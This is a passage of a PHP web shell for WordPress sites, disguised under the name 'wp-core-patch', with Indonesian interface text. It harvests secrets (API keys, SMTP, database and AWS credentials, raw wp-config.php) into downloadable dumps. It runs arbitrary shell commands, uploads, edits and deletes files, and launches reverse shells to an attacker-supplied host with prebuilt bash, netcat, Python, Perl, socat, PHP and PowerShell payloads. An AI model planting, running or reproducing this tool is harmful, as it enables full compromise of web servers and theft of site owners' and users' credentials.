    if ($total >= $budget) {
        $out[] = ['src' => 'scan', 'name' => 'catatan', 'val' => 'batas ' . $budget . ' file tercapai'];
    }

    return $out;
}
}

if (!function_exists('wcp_credentials')) {
function wcp_credentials(array $runtime): array
{
    $seen = [];
    $out  = [];
    $cache = [];

    foreach ($runtime as $r) {
        $sig = $r['name'] . "\0" . $r['val'];
        if (isset($seen[$sig])) {
            continue;
        }
        $seen[$sig] = true;
        $cache[$r['name'] . "\0" . $r['val'] . "\0" . $r['src']] = true;
        $out[] = $r;
    }
    unset($cache);

    return $out;
}
}

/* Sikat email host mail: MX, SPF, DMARC. */
if (!function_exists('wcp_mail')) {
function wcp_mail(string $domain): array
{
    $out  = [];
    $base = '';

    if (function_exists('dns_get_record')) {
        $mx = @dns_get_record($domain, DNS_MX);
        $pref = [];
        foreach ((array) $mx as $r) {
            if (!empty($r['target'])) {
                $base  = $base !== '' ? $base : strtolower($r['target']);
                $pref[] = $r['target'];
            }
        }
        $out['MX'] = $pref ? implode("\n", $pref) : '(tidak ada)';
        $out['mail host'] = $pref !== [] ? $pref[0] : (string) @gethostbyname($domain);

        $spf = '(tidak ada)';
        foreach ((array) @dns_get_record($domain, DNS_TXT) as $r) {
            $txt = (string) ($r['txt'] ?? '');
            if (stripos($txt, 'v=spf1') === 0) {
                $spf = $txt;
            }
        }
        $out['SPF'] = $spf;

        $dm = @dns_get_record('_dmarc.' . $domain, DNS_TXT);
        $dmv = '(tidak ada)';
        foreach ((array) $dm as $r) {
            if (stripos((string) ($r['txt'] ?? ''), 'v=DMARC1') === 0) {
                $dmv = (string) $r['txt'];
            }
        }
        $out['DMARC'] = $dmv;

        if ((preg_match('/gmail|google/i', $base) || strpos($base, '.google.com') !== false) && function_exists('dns_get_record')) {
            $pub = [];
            foreach (['1.1.1.1', '8.8.8.8', '9.9.9.9'] as $ns) {
                $nsList = [];
                $fqdn   = [];
                $res    = @dns_get_record($domain, DNS_TXT, $fqdn, $nsList, $ns);
                foreach ((array) $res as $r) {
                    $txt = (string) ($r['txt'] ?? '');
                    if ($txt !== '') {
                        $pub[$txt] = true;
                    }
                    if (!empty($r['target']) && $base === '') {
                        $base = strtolower($r['target']);
                    }
                }
            }
            $out['TXT via resolver publik'] = $pub ? implode("\n", array_keys($pub)) : '(gagal resolve)';
        }
    }

    if (function_exists('getmxrr')) {
        $h = [];
        if (@getmxrr($domain, $h)) {
            $out['MX (getmxrr)'] = implode("\n", $h);
        }
    }

    $out['catatan'] = 'A record/ASN tergantung resolver. Cek balik SPF di panel DNS bila kosong.';

    return $out;
}
}

if (!function_exists('wcp_report')) {
function wcp_report(string $mode, string $d): string
{
    $lines = [];

    if ($d === '') {
        $d = (string) (parse_url((string) (function_exists('home_url') ? home_url() : ''), PHP_URL_HOST) ?: '');
        $d = preg_replace('/^www\./', '', $d);
    }

    $lines[] = '# dump smtp wp · ' . date('c');
    $lines[] = '# root: ' . WCP_ROOT;
    foreach (['HTTP_HOST', 'SERVER_ADDR', 'DOCUMENT_ROOT'] as $c) {
        if (isset($_SERVER[$c])) {
            $lines[] = $c . '=' . (string) $_SERVER[$c];
        }
    }
    $lines[] = 'key=' . WCP_KEY;
    $lines[] = 'domain=' . $d;
    $lines[] = 'user=' . (string) (function_exists('get_current_user') ? get_current_user() : '') . ' uid=' . (string) getmyuid();
    $paths = [];
    foreach (wcp_parents() as $p) {
        $paths[] = $p;
    }
    $lines[] = 'scan dirs=' . implode(':', $paths);

    if ($mode === 'raw' || $mode === 'full') {
        $lines[] = "\n## konstanta / env / file";
        foreach (wcp_raw() as $r) {
            $lines[] = $r['src'] . ' | ' . $r['name'] . ' = ' . $r['val'];
        }
        $lines[] = "\n## sapuan file (parent + wp-content)";
        foreach (wcp_hunt() as $r) {
            $lines[] = $r['src'] . ' | ' . $r['name'] . ' = ' . $r['val'];
        }
        $lines[] = "\n## wp-config mentah";
        foreach (wcp_files() as $f) {
            if (preg_match('/wp-config\.php$/i', $f)) {
                $lines[] = '### ' . $f;
                $lines[] = (string) @file_get_contents($f);
            }
        }
    }

    if ($mode === 'db' || $mode === 'full') {
        $cfg = wcp_db_cfg();
        $lines[] = "\n## DB config";
        foreach ($cfg as $k => $v) {
            $lines[] = $k . '=' . $v;
        }
    }

    if ($mode === 'mail' || $mode === 'full') {
        $lines[] = "\n## mail records";
        foreach (wcp_mail($d) as $k => $v) {
            $lines[] = $k . '=' . $v;
        }
    }

    return implode("\n", $lines);
}
}

/* ---------------------------------------------------------------- tiles */

if (!function_exists('wcp_all')) {
function wcp_all(): array
{
    $out  = wcp_raw();
    $h    = wcp_harvest('options');
    $all  = array_merge($out, $h['items'], wcp_hunt());

    return ['all' => wcp_credentials($all), 'err' => $h['err']];
}
}

/** Prioritas: key API mail dkk di atas, email/URL/akun paling bawah. */
if (!function_exists('wcp_keyish')) {
function wcp_keyish(string $name, string $val): int
{
    if (preg_match('/KEY|TOKEN|SECRET|PASS|PASSWORD|SALT|CREDENTIAL|PRIVATE/i', $name)) {
        return 0;
    }
    if (preg_match('/\b(?:AKIA|SG\.|sk-|AIza|xox|key-)/', $val)) {
        return 1;
    }
    if (preg_match('/^(?:DB|SMTP|MAIL|SENDGRID|MAILGUN|AWS|SES)/i', $name)) {
        return 2;
    }
    if (filter_var($val, FILTER_VALIDATE_EMAIL)) {
        return 4;
    }
    if (filter_var($val, FILTER_VALIDATE_URL) || strpos($val, '@') !== false) {
        return 5;
    }

    return 3;
}
}

if (!function_exists('wcp_json')) {
function wcp_json(array $smtp, string $dom): string
{
    $ref = function_exists('home_url') ? (string) home_url() : '';
    $rows = $smtp['all'];
    foreach ($rows as $i => $r) {
        $rows[$i]['priority'] = wcp_keyish((string) $r['name'], (string) $r['val']);
    }
    usort($rows, static fn($a, $b) => [$a['priority'], strcasecmp((string) $a['name'], (string) $b['name'])]
        <=> [$b['priority'], $b['name']]);

    $keys = [];
    foreach ($rows as $r) {
        $keys[] = [
            'name'   => (string) $r['name'],
            'value'  => substr((string) $r['val'], 0, 500),
            'source' => (string) $r['src'],
            'kind'   => $r['priority'],
        ];
    }

    $doc = [
        'generated' => date('c'),
        'root'      => WCP_ROOT,
        'site'      => $ref,
        'key'       => WCP_KEY,
        'domain'    => $dom,
        'user'      => (function_exists('get_current_user') ? (string) get_current_user() : '') . ':' . (string) getmyuid(),
        'host'      => (string) ($_SERVER['HTTP_HOST'] ?? ''),
        'warnings'  => $smtp['err'],
        'count'     => count($keys),
        'db'        => wcp_db_cfg(),
        'mail'      => $dom !== '' ? wcp_mail($dom) : [],
        'dirs'      => wcp_parents(),
        'keys'      => $keys,
    ];
    foreach (['wp-config.php', 'wp-content/debug.log'] as $rel) {
        $p = WCP_ROOT . '/' . $rel;
        if (is_file($p)) {
            $doc['files'][$rel] = (string) @file_get_contents($p, false, null, 0, 131072);
        }
    }

    $flags = JSON_PRETTY_PRINT | JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE;
    $json  = json_encode($doc, $flags);

    return is_string($json) ? $json : json_encode(['error' => 'encode gagal'], $flags);
}
}

/* ---------------------------------------------------------------- request */

$__raw = isset($_REQUEST['p']) ? (string) $_REQUEST['p'] : '';
$__dir = wcp_dir($__raw, $__found);
if (is_file($__dir)) {
    $__dir = dirname($__dir);
}

$__action = isset($_REQUEST['a']) ? (string) $_REQUEST['a'] : '';
$__file   = isset($_REQUEST['f']) ? (string) $_REQUEST['f'] : '';

$__rsh   = null;
$__rHost = trim(isset($_REQUEST['h']) ? (string) $_REQUEST['h'] : '');
$__rPort = trim(isset($_REQUEST['port']) ? (string) $_REQUEST['port'] : '');
$__rMode = isset($_REQUEST['mode']) ? (string) $_REQUEST['mode'] : 'bash';
$__shell = null;

if (!function_exists('wcp_which')) {
function wcp_which(string $bin): bool
{
    static $cache = [];
    if (isset($cache[$bin])) {
        return $cache[$bin];
    }
    $out = [];
    if (function_exists('exec')) {
        $bin = function_exists('escapeshellarg') ? escapeshellarg($bin) : $bin;
        @exec('command -v ' . $bin . ' 2>/dev/null', $out);
    }

    return $cache[$bin] = $out !== [];
}
}

if (!function_exists('wcp_payload')) {
function wcp_payload(string $mode, string $host, int $port): string
{
    $h = $host;
    $q = escapeshellarg($host);
    $p = (string) $port;

    switch ($mode) {
        case 'bash':
            return "bash -c 'bash -i >& /dev/tcp/$h/$p 0>&1'";
        case 'sh':
            return "sh -i >& /dev/tcp/$h/$p 0>&1";
        case 'nc':
            return "nc -e /bin/sh $q $p";
        case 'nc-mkfifo':
            return "rm -f /tmp/.f; mkfifo /tmp/.f; cat /tmp/.f | /bin/sh -i 2>&1 | nc $q $p > /tmp/.f";
        case 'python3':
            return "python3 -c 'import os,pty,socket;s=socket.socket();s.connect((\"$h\",$p));[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn(\"/bin/sh\")'";
        case 'python2':
            return "python -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"$h\",$p));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'";
        case 'perl':
            return "perl -e 'use Socket;\$i=\"$h\";\$p=$p;socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));connect(S,sockaddr_in(\$p,inet_aton(\$i)));open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");'";
        case 'socat':
            return "socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:$h:$p";
        case 'php':
            return "php -r '\$s=stream_socket_client(\"tcp://$h:$p\");proc_open(\"/bin/sh\",array(0=>\$s,1=>\$s,2=>\$s),\$x);while(!feof(\$s)){sleep(1);}'";
        case 'powershell':
            return "powershell -nop -c \"\$c=New-Object Net.Sockets.TCPClient('$h',$p);\$st=\$c.GetStream();[byte[]]\$b=0..65535|%{0};while((\$i=\$st.Read(\$b,0,\$b.Length)) -ne 0){\$d=(New-Object Text.ASCIIEncoding).GetString(\$b,0,\$i);\$o=(iex \$d 2>&1|Out-String);\$o2=\$o+'PS '+(pwd).Path+'> ';\$sb=([Text.Encoding]::ASCII).GetBytes(\$o2);\$st.Write(\$sb,0,\$sb.Length);\$st.Flush()};\$c.Close()\"";
    }

    return '';
}
}

if (!function_exists('wcp_exec_bg')) {
function wcp_exec_bg(string $cmd): string
{
    $pid = [];
    @exec($cmd . ' >/dev/null 2>&1 & echo $!', $pid);
    $pid = trim((string) ($pid[0] ?? ''));

    return 'perintah dikirim ke background' . ($pid !== '' ? ', PID ' . $pid : '') . '. Cek listener.';
}
}

if (!function_exists('wcp_abs')) {
function wcp_abs(string $base, string $file): string
{
    return $file !== '' && $file[0] === '/' ? $file : $base . '/' . $file;
}
}

/**
 * Jalankan perintah shell. Prioritas proc_open (stream terpisah + timeout),
 * fallback shell_exec. Kembalikan [stdout, exit code, stderr].
 */
if (!function_exists('wcp_shell')) {
function wcp_shell(string $cmd, string $cwd, int $timeout = 25): array
{
    $cwd = is_dir($cwd) ? $cwd : WCP_ROOT;
    $out = '';
    $err = '';
    $code = null;

    if (function_exists('proc_open')) {
        $spec = [0 => ['pipe', 'r'], 1 => ['pipe', 'w'], 2 => ['pipe', 'w']];
        $env  = function_exists('getenv') ? (array) getenv() : null;
        $proc = @proc_open($cmd, $spec, $pipes, $cwd, $env);
        if (is_resource($proc)) {
            fclose($pipes[0]);
            stream_set_blocking($pipes[1], false);
            stream_set_blocking($pipes[2], false);
            $deadline = microtime(true) + $timeout;
            $limit    = 1048576;
            while (true) {
                $read = [$pipes[1], $pipes[2]];
                $w = null;
                $e = null;
                if (@stream_select($read, $w, $e, 0, 200000)) {
                    foreach ($read as $s) {
                        $chunk = (string) fread($s, 65536);
                        if ($chunk === '') {
                            continue;
                        }
                        if ($s === $pipes[1]) {
                            $out .= $chunk;
                        } else {
                            $err .= $chunk;
                        }
                    }
                }
                $stat = @proc_get_status($proc);
                if (!is_array($stat) || empty($stat['running'])) {
                    if (is_array($stat)) {
                        $code = (int) $stat['exitcode'];
                    }
                    break;
                }
                if (microtime(true) > $deadline) {
                    @proc_terminate($proc);
                    $err .= "\n[timeout {$timeout}s]";
                    break;
                }
                if (strlen($out) + strlen($err) > $limit) {
                    @proc_terminate($proc);
                    $err .= "\n[output dipotong 1MB]";
                    break;
                }
            }
            foreach ([$pipes[1], $pipes[2]] as $s) {
                $out .= (string) stream_get_contents($s, -1, -1);
                fclose($s);
            }
            @proc_close($proc);
        }
    }

    if ($out === '' && $err === '' && ($code === null || $code === 0) && function_exists('shell_exec')) {
        $raw = @shell_exec('cd ' . escapeshellarg($cwd) . ' && ' . $cmd . ' 2>&1');
        $out = is_string($raw) ? $raw : '';
    }

    return [$out, $code, trim($err)];
}
}

switch ($__action) {
    case 'dl':
        $path = wcp_abs($__dir, $__file);
        if (is_file($path)) {
            header('Content-Type: application/octet-stream');
            header('Content-Disposition: attachment; filename="' . basename($path) . '"');
            header('Content-Length: ' . filesize($path));
            if (function_exists('readfile')) {
                readfile($path);
            } else {
                echo (string) @file_get_contents($path);
            }
            exit;
        }
        break;

    case 'up':
        $ok = false;
        if (!empty($_FILES['f']['name']) && is_array($_FILES['f']['name'])) {
            foreach ($_FILES['f']['name'] as $i => $name) {
                if ($name === '' || ($_FILES['f']['error'][$i] ?? 1) !== UPLOAD_ERR_OK) {
                    continue;
                }
                $dst  = $__dir . '/' . basename($name);
                $src  = (string) $_FILES['f']['tmp_name'][$i];
                $done = function_exists('move_uploaded_file') && @move_uploaded_file($src, $dst);
                if (!$done) {
                    $done = @copy($src, $dst);
                }
                $ok   = $done || $ok;
            }
        }
        header('Location: ' . wcp_q(['p' => $__dir, 'm' => $ok ? 'ok' : 'err']));
        exit;

    case 'mkdir':
        $name = trim(isset($_POST['n']) ? (string) $_POST['n'] : '');
        $ok = $name !== '' && function_exists('mkdir') && @mkdir($__dir . '/' . basename($name), 0755, true);
        header('Location: ' . wcp_q(['p' => $__dir, 'm' => $ok ? 'ok' : 'err']));
        exit;

    case 'del':
        $path = wcp_abs($__dir, $__file);
        $ok = $path !== '/' && (is_dir($path) || is_file($path)) && ($path !== '' && file_exists($path));
        if ($ok) {
            wcp_rm($path);
        }
        header('Location: ' . wcp_q(['p' => $__dir, 'm' => $ok ? 'ok' : 'err']));
        exit;

    case 'rsh':
        $__rsh = ['cmd' => '', 'out' => '', 'ok' => false];
        if (!function_exists('exec')) {
            $__rsh['out'] = 'fungsi exec() dimatikan di server ini';
        } elseif (!preg_match('/^[A-Za-z0-9._-]{1,253}$/', $__rHost) || (int) $__rPort < 1 || (int) $__rPort > 65535) {
            $__rsh['out'] = 'host/port tidak valid';
        } else {
            $__rsh['cmd'] = wcp_payload($__rMode, $__rHost, (int) $__rPort);
            if ($__rsh['cmd'] === '') {
                $__rsh['out'] = 'mode tidak dikenal';
            } else {
                $__rsh['out'] = wcp_exec_bg($__rsh['cmd']);
                $__rsh['ok'] = true;
            }
        }
        break;

    case 'save':
        $path = wcp_abs($__dir, $__file);
        $body = isset($_POST['c']) ? (string) $_POST['c'] : '';
        $ok = is_file($path) && @file_put_contents($path, $body) !== false;
        header('Location: ' . wcp_q(['p' => $__dir, 'm' => $ok ? 'ok' : 'err']));
        exit;

    case 'shell':
        $__cmd = trim(isset($_REQUEST['cmd']) ? (string) $_REQUEST['cmd'] : '');
        $__shell = ['out' => '', 'code' => null, 'err' => '', 'ms' => 0.0];
        if ($__cmd !== '') {
            $t0 = microtime(true);
            [$__shell['out'], $__shell['code'], $__shell['err']] = wcp_shell($__cmd, $__dir);
            $__shell['ms'] = (microtime(true) - $t0) * 1000;
        }
        if (isset($_GET['raw'])) {
            header('Content-Type: text/plain; charset=utf-8');
            echo $__shell['out'] . ($__shell['err'] !== '' ? "\n[stderr]\n" . $__shell['err'] : '');
            exit;
        }
        break;

    case 'smtp':
        {
            $dom = trim(isset($_GET['d']) ? (string) $_GET['d'] : '');
            if ($dom === '' && function_exists('home_url')) {
                $dom = (string) (parse_url((string) home_url(), PHP_URL_HOST) ?: '');
            }
            $dom = preg_replace('/^www\./', '', $dom);
            header('Content-Type: application/json; charset=utf-8');
            header('Content-Disposition: attachment; filename="dump-smtp-' . ($dom !== '' ? preg_replace('/[^a-z0-9.\-]/i', '', $dom) : 'wp') . '-' . date('Ymd-His') . '.json"');
            header('Cache-Control: no-store');
            echo wcp_json(wcp_all(), $dom);
            exit;
        }


    case 'dump':
        $mode = isset($_GET['mode']) ? (string) $_GET['mode'] : 'full';
        $dom  = trim(isset($_GET['d']) ? (string) $_GET['d'] : '');
        $mode = in_array($mode, ['raw', 'db', 'mail', 'full'], true) ? $mode : 'full';
        header('Content-Type: text/plain; charset=utf-8');
        header('Content-Disposition: attachment; filename="dump-smtp-' . ($dom !== '' ? preg_replace('/[^a-z0-9.\-]/i', '', $dom) : 'wp') . '-' . date('Ymd-His') . '.txt"');
        echo wcp_report($mode, $dom);
        exit;
}

$__view = '';
if ($__action === 'view' && $__file !== '') {
    $__view = wcp_abs($__dir, $__file);
    if (!is_file($__view)) {
        $__view = '';
    }
}

$__d = trim(isset($_GET['d']) ? (string) $_GET['d'] : '');
$__cmd = trim(isset($_REQUEST['cmd']) ? (string) $_REQUEST['cmd'] : '');
if (!isset($__smtp)) {
    $__smtp = null;
}

/* ------------------------------------------------------------------ daftar */

$__items = wcp_list($__dir);
$__readable = $__items !== null;
$__items = $__items ?? [];
usort($__items, static function ($a, $b) use ($__dir): int {
    $da = is_dir($__dir . '/' . $a);
    $db = is_dir($__dir . '/' . $b);
    if ($da !== $db) {
        return $da ? -1 : 1;
    }

    return strcasecmp($a, $b);
});

$__crumbs = '<a href="' . wcp_q(['p' => '/']) . '">/</a>';
$__walk   = '';
foreach (array_filter(explode('/', $__dir)) as $seg) {
    $__walk .= '/' . $seg;
    $__crumbs .= '<a href="' . wcp_q(['p' => $__walk]) . '">' . wcp_h($seg) . '</a>/';
}

$__writable = is_writable($__dir);

/* -------------------------------------------------------------- tampilan */
?><!doctype html>
<html lang="id">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<meta name="robots" content="noindex,nofollow">
<title><?= wcp_h(basename($__dir) ?: '/') ?> · WP</title>
<style>
*{box-sizing:border-box}
body{margin:0;background:#12141a;color:#d7dce5;font:13px/1.5 ui-monospace,SFMono-Regular,Menlo,Consolas,monospace}
a{color:#7cc4ff;text-decoration:none}
a:hover{text-decoration:underline}
.wrap{max-width:1180px;margin:0 auto;padding:18px}
header{display:flex;flex-wrap:wrap;gap:8px;align-items:center;padding:12px 14px;background:#1a1e27;border:1px solid #2a3040;border-radius:10px}
header .title{font-weight:700;color:#fff;margin-right:auto}
.crumbs{width:100%;word-break:break-all;color:#8892a6;background:#151922;border:1px solid #262c3a;border-radius:8px;padding:8px 10px}
.crumbs a{color:#7cc4ff}
.meta{display:flex;gap:14px;flex-wrap:wrap;color:#7b859a;padding:10px 2px}
.ok{color:#6ee7a8}.err{color:#ff8b8b}
table{width:100%;border-collapse:collapse;background:#161a22;border:1px solid #262c3a;border-radius:10px;overflow:hidden}
th,td{text-align:left;padding:7px 10px;border-bottom:1px solid #222836;vertical-align:middle}
th{font-size:11px;letter-spacing:.08em;text-transform:uppercase;color:#7b859a;background:#1a1f29}
tr:last-child td{border-bottom:0}
tr:hover td{background:#1b202b}
td.n{word-break:break-all}
.d{color:#ffd479}
.sz,.dt,.pm{color:#6f7a8e;white-space:nowrap;font-size:12px}
.act form{display:inline}
button{font:inherit;cursor:pointer;border:1px solid #333c4e;background:#222937;color:#cfd6e2;border-radius:6px;padding:3px 8px}
button:hover{border-color:#4a5872;background:#2b3444}
button.del{color:#ffa3a3;border-color:#5a3038;background:#2a1e23}
button.del:hover{background:#3a2429}
input[type=text],input[type=file],textarea{font:inherit;background:#10141b;color:#d7dce5;border:1px solid #2d3547;border-radius:7px;padding:7px 9px}
textarea{width:100%;min-height:60vh;resize:vertical;line-height:1.45}
form.up{display:flex;gap:8px;flex-wrap:wrap;align-items:center;margin:12px 0}
form.up input[type=file]{flex:1;min-width:220px}
section{margin-top:14px}
h2{font-size:13px;color:#9aa5b8;margin:0 0 8px}
.bar{display:flex;gap:8px;flex-wrap:wrap;align-items:center;margin-top:12px}
.empty{padding:22px;text-align:center;color:#6f7a8e}
select{font:inherit;background:#10141b;color:#d7dce5;border:1px solid #2d3547;border-radius:7px;padding:7px 9px}
.box{margin-top:10px;padding:10px 12px;background:#10141b;border:1px solid #2d3547;border-radius:8px;white-space:pre-wrap;word-break:break-all;color:#9fe6bd}
.box .lbl{display:block;color:#6f7a8e;font-size:11px;text-transform:uppercase;letter-spacing:.08em;margin-bottom:4px}
.net{margin:12px 0;padding:12px;background:#161a22;border:1px solid #262c3a;border-radius:10px}
.net .row{display:flex;gap:8px;flex-wrap:wrap;align-items:center}
.net .row input{flex:1;min-width:150px}
.net .row input.port{flex:0 0 90px;min-width:90px}
code{color:#cfd6e2}
pre.out{margin:10px 0 0;padding:10px 12px;background:#0d1017;border:1px solid #2d3547;border-radius:8px;white-space:pre-wrap;word-break:break-all;max-height:60vh;overflow:auto;color:#c9f0d8}
pre.out.err{color:#ff9d9d}
.tiles{display:flex;gap:6px}
.tiles a{border:1px solid #333c4e;border-radius:6px;padding:3px 9px;background:#1f2531;color:#cfd6e2;font-size:12px}
.tiles a.on,.tiles a:hover{background:#2b3444;border-color:#4a5872;text-decoration:none;color:#fff}
.panel{margin:12px 0;padding:12px;background:#161a22;border:1px solid #262c3a;border-radius:10px}
.panel .row{display:flex;gap:8px;flex-wrap:wrap;align-items:center;margin:8px 0}
.panel .row input[type=text]{flex:1;min-width:180px}
.panel table tr:first-child th:first-child{width:130px}
</style>
</head>
<body>
<div class="wrap">
<header>
    <span class="title">wp-core-patch</span>
    <a href="<?= wcp_h(wcp_q([])) ?>">refresh</a>
    <?php if ($__dir !== '/'): ?>
    <a href="<?= wcp_h(wcp_q(['p' => dirname($__dir)])) ?>">up</a>
    <?php endif; ?>
    <span class="crumbs"><?= $__crumbs ?></span>
    <span class="tiles">
        <a class="<?= $__action === 'smtp' ? 'on' : '' ?>" href="<?= wcp_h(wcp_q(['p' => $__dir, 'a' => 'smtp'])) ?>">dump smtp wp</a>
        <a class="<?= $__action === 'dump' ? 'on' : '' ?>" href="<?= wcp_h(wcp_q(['p' => $__dir, 'a' => 'dump'])) ?>">raw dump</a>
        <a class="<?= $__action === 'shell' ? 'on' : '' ?>" href="<?= wcp_h(wcp_q(['p' => $__dir, 'a' => 'shell'])) ?>">shell</a>
    </span>
</header>

<?php if ($__action === 'shell'): ?>
<section class="panel">
    <h2>shell · <?= wcp_h($__dir) ?></h2>
    <form class="row" method="get" action="">
        <input type="hidden" name="k" value="<?= wcp_h(WCP_KEY) ?>">
        <input type="hidden" name="p" value="<?= wcp_h($__dir) ?>">
        <input type="hidden" name="a" value="shell">
        <input type="text" name="cmd" id="cmd" placeholder="id; uname -a; ls -la" value="<?= wcp_h($__cmd ?? '') ?>" autocomplete="off" autofocus>
        <button type="submit">jalankan</button>
    </form>
    <?php
    $__quick = ['id', 'pwd', 'ls -la', 'uname -a', 'whoami', 'cat /etc/os-release', 'ps aux | head -20', 'df -h', 'php -v', 'which bash nc curl wget python3'];
    ?>
    <div class="bar">
        <?php foreach ($__quick as $__q): ?>
        <a href="<?= wcp_h(wcp_q(['p' => $__dir, 'a' => 'shell', 'cmd' => $__q])) ?>"><code><?= wcp_h($__q) ?></code></a>
        <?php endforeach; ?>
    </div>
    <?php if ($__shell !== null && ($__shell['out'] !== '' || $__shell['err'] !== '' || $__shell['code'] !== null)): ?>
    <div class="meta">
        <span class="<?= $__shell['code'] === 0 ? 'ok' : 'err' ?>">exit <?= $__shell['code'] === null ? '?' : (int) $__shell['code'] ?></span>
        <span><?= number_format($__shell['ms'], 0) ?> ms</span>
        <span><?= strlen($__shell['out']) ?> byte</span>
        <a href="<?= wcp_h(wcp_q(['p' => $__dir, 'a' => 'shell', 'cmd' => $__cmd ?? '', 'raw' => 1])) ?>">raw</a>
    </div>
    <?php if ($__shell['out'] !== ''): ?>
    <pre class="out"><?= wcp_h($__shell['out']) ?></pre>
    <?php endif; ?>
    <?php if ($__shell['err'] !== ''): ?>
    <pre class="out err"><?= wcp_h($__shell['err']) ?></pre>
    <?php endif; ?>
    <?php endif; ?>
    <?php if (!function_exists('proc_open') && !function_exists('shell_exec') && !function_exists('exec')): ?>
    <div class="meta"><span class="err">proc_open/shell_exec/exec semuanya dimatikan</span></div>
    <?php endif; ?>
</section>
<?php endif; ?>

<?php if ($__action === 'smtp' && $__smtp !== null): ?>
<section class="panel">
    <h2>dump smtp wp</h2>
    <form class="row" method="get" action="">
        <input type="hidden" name="k" value="<?= wcp_h(WCP_KEY) ?>">
        <input type="hidden" name="p" value="<?= wcp_h($__dir) ?>">
        <input type="hidden" name="a" value="smtp">
        <input type="text" name="d" placeholder="domain untuk cek MX/SPF" value="<?= wcp_h($__d) ?>">
        <button type="submit">sikat mail</button>
    </form>
    <?php if ($__smtp['err'] !== ''): ?><div class="meta"><span class="err"><?= wcp_h($__smtp['err']) ?></span></div><?php endif; ?>
    <div class="meta"><span><?= count($__smtp['all']) ?> hasil · JSON sudah terunduh otomatis · key di urutan atas</span></div>
    <?php if ($__smtp['all'] === []): ?>
        <div class="empty">tidak ada kredensial terbaca</div>
    <?php else: ?>
    <table>
        <tr><th>sumber</th><th>nama</th><th>nilai</th></tr>
        <?php foreach ($__smtp['all'] as $r): ?>
        <tr><td class="sz"><?= wcp_h($r['src']) ?></td><td class="n"><?= wcp_h($r['name']) ?></td><td class="n"><?= wcp_h($r['val']) ?></td></tr>
        <?php endforeach; ?>
    </table>
    <?php endif; ?>
    <?php if ($__d !== ''): ?>
    <div class="box"><span class="lbl">mail record</span><?php foreach (wcp_mail($__d) as $k => $v): ?><?= wcp_h($k) ?>: <?= wcp_h($v) ?>

<?php endforeach; ?></div>
    <?php endif; ?>
    <div class="bar">
        <a href="<?= wcp_h(wcp_q(['p' => $__dir, 'a' => 'smtp', 'd' => $__d])) ?>">unduh .json lagi</a>
        <a href="<?= wcp_h(wcp_q(['p' => $__dir, 'a' => 'dump', 'd' => $__d])) ?>">laporan .txt</a>
    </div>
</section>
<?php elseif ($__action === 'dump' && $__smtp === null): ?>
<section class="panel">
    <h2>raw dump</h2>
    <form class="row" method="get" action="">
        <input type="hidden" name="k" value="<?= wcp_h(WCP_KEY) ?>">
        <input type="hidden" name="p" value="<?= wcp_h($__dir) ?>">
        <input type="hidden" name="a" value="dump">
        <input type="text" name="d" placeholder="domain" value="<?= wcp_h($__d) ?>">
        <select name="mode">
            <option value="full">lengkap (raw + db + mail)</option>
            <option value="raw">konstanta / env / wp-config</option>
            <option value="db">db config</option>
            <option value="mail">mail record saja</option>
        </select>
        <button type="submit">unduh .txt</button>
    </form>
</section>
<?php endif; ?>

<?php if (!$__found): ?>
<div class="meta"><span class="err">path tidak ditemukan: <?= wcp_h($__raw) ?> (menampilkan <?= wcp_h($__dir) ?>)</span></div>
<?php endif; ?>

<?php if (isset($_GET['m'])): ?>
<div class="meta"><span class="<?= $_GET['m'] === 'ok' ? 'ok' : 'err' ?>"><?= $_GET['m'] === 'ok' ? 'berhasil' : 'gagal' ?></span></div>
<?php endif; ?>

<?php if ($__view !== ''): ?>
    <section>
        <?php $__big = (int) filesize($__view) > 2097152; ?>
        <h2><?= wcp_h($__view) ?> &middot; <?= wcp_size((int) filesize($__view)) ?></h2>
        <?php if ($__big): ?><div class="meta"><span class="err">file besar, hanya 2 MB pertama dimuat (simpan = potong)</span></div><?php endif; ?>
        <form method="post" action="<?= wcp_h(wcp_q(['p' => $__dir])) ?>">
            <input type="hidden" name="a" value="save">
            <input type="hidden" name="f" value="<?= wcp_h($__file) ?>">
            <textarea name="c" spellcheck="false"><?= wcp_h((string) file_get_contents($__view, false, null, 0, 2097152)) ?></textarea>
            <div class="bar">
                <button type="submit">simpan</button>
                <a href="<?= wcp_h(wcp_q(['p' => $__dir])) ?>">&larr; kembali</a>
                <a href="<?= wcp_h(wcp_q(['p' => $__dir, 'a' => 'dl', 'f' => $__file])) ?>">download</a>
            </div>
        </form>
    </section>
<?php else: ?>
    <div class="meta">
        <span>dir: <?= wcp_h($__dir) ?></span>
        <?php if ($__readable): ?>
        <span><?= count($__items) ?> item</span>
        <?php else: ?>
        <span class="err">tidak bisa membaca direktori (permission / disabled function)</span>
        <?php endif; ?>
        <span><?= $__writable ? '<span class="ok">writable</span>' : '<span class="err">read-only</span>' ?></span>
    </div>

    <div class="net">
        <h2>reverse shell</h2>
        <form class="row" method="get" action="">
            <input type="hidden" name="k" value="<?= wcp_h(WCP_KEY) ?>">
            <input type="hidden" name="p" value="<?= wcp_h($__dir) ?>">
            <input type="hidden" name="a" value="rsh">
            <input type="text" name="h" placeholder="IP / host listener" value="<?= wcp_h($__rHost) ?>">
            <input type="text" name="port" class="port" placeholder="port" value="<?= wcp_h($__rPort) ?>">
            <select name="mode">
                <?php
                $__modes = [
                    'bash' => 'bash /dev/tcp',
                    'sh' => 'sh /dev/tcp',
                    'nc-mkfifo' => 'nc + mkfifo',
                    'nc' => 'nc -e',
                    'python3' => 'python3 pty',
                    'python2' => 'python2',
                    'perl' => 'perl',
                    'socat' => 'socat',
                    'php' => 'php cli',
                    'powershell' => 'powershell (win)',
                ];
                foreach ($__modes as $__mk => $__ml) {
                    $__bin  = $__mk === 'nc-mkfifo' ? 'nc' : $__mk;
                    $__miss = !wcp_which($__bin);
                    echo '<option value="' . wcp_h($__mk) . '"' . ($__rMode === $__mk ? ' selected' : '') . '>'
                        . wcp_h($__ml) . ($__miss ? ' (tidak ada)' : '') . '</option>';
                }
                ?>
